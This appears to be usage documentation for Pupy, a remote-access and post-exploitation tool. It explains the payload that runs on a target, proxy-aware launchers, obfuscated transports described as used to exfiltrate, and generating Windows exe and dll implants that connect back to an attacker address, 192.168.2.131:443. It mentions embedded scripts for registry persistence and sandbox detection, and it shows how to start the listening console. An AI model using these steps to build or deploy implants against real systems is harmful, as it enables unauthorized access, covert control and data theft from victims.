# The client
The "client" thereafter refers to pupy's payload (pp.py) running on the target, independently of who initiate the connection (bind or reverse shell).

##the launchers
Pupy launchers is an abstraction layer to change the behavior of pupy clients before the connection starts.
You can list available launchers with the command :
```bash
$ python pp.py -h
usage: pp.py [-h] {simple,auto_proxy} ...
```
There is currently two launchers. Each launcher's arguments can be displayed with the command : 
```bash
python pp.py <launcher> -h
```
```bash
$ python pp.py simple -h
usage: simple [-h] --host <host:port>
              [--transport {obfs3,tcp_ssl_proxy,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit,tcp_cleartext_proxy}]
              ...
```
The `simple` launcher doesn't do anything special before connecting to the server using the configured transport.
The `auto_proxy` launcher will try to connect directly to the server. But if it fails, it will try to find the proxy configuration by various methods depending on the OS and attempt to connect using each potential proxy found. 

## the transports
The transport define what protocol pupy will use to exfiltrate. Transports are usually customizable through the launcher options. The default transport used if none is supplied is tcp_ssl. Note that Pupy is compatible with obfsproxy's awesome transports like [obfs3](https://gitweb.torproject.org/pluggable-transports/obfsproxy.git/tree/doc/obfs3/obfs3-protocol-spec.txt) or [scramblesuit](http://www.cs.kau.se/philwint/scramblesuit/).

##generate binaries
pp.py can be run on windows, linux and osx directly if the dependencies are in the python path. However some functionalities won't work like the process migration that needs the compiled binaries to work on windows.
###on windows
To generate binaries on windows you can use the precompiled binaries templates :
```bash
$ ./pupygen.py -h
usage: pupygen.py [-h] [-t {exe_x86,exe_x64,dll_x86,dll_x64}] [-o OUTPUT]
                  [-s OFFLINE_SCRIPT]
                  {simple,auto_proxy} ...
$ ./pupygen.py auto_proxy -h
usage: auto_proxy [-h] --host <host:port>
                  [--transport {obfs3,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit}]
                  ...
$ ./pupygen.py auto_proxy --host 192.168.2.131:443
binary generated with config :
OUTPUT_PATH = /opt/pupy/pupy/pupyx86.exe
LAUNCHER = 'auto_proxy'
LAUNCHER_ARGS = ['--host', '192.168.2.131:443']
OFFLINE_SCRIPT = None
```
pupygen.py can embed an offline script with the exe/dll you generate. This script will be executed before connecting back and can be used to add some offline capabilities like adding persistence through registry, checking for sandboxed environment, ... etc
###on linux
```bash
pyinstaller --onefile /full_path/pupy/pupy/pp.py
```
###on osx
```bash
pyinstaller --onefile /full_path/pupy/pupy/pp.py
```
# The server
To start the server, you can simply start pupysh.py on the correct port with the correct transport
```bash
./pupysh.py -h
usage: pupysh [-h] [--log-lvl {DEBUG,INFO,WARNING,ERROR}] [--version]
                  [--transport {obfs3,tcp_ssl_proxy,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit,tcp_cleartext_proxy}]
                  [--port PORT]

Pupy console

optional arguments:
  -h, --help            show this help message and exit
  --log-lvl {DEBUG,INFO,WARNING,ERROR}, --lvl {DEBUG,INFO,WARNING,ERROR}
                        change log verbosity
  --version             print version and exit
  --transport {obfs3,tcp_ssl_proxy,tcp_cleartext,tcp_ssl,tcp_base64,scramblesuit,tcp_cleartext_proxy}
                        change the transport ! :-)
  --port PORT, -p PORT  change the listening port

```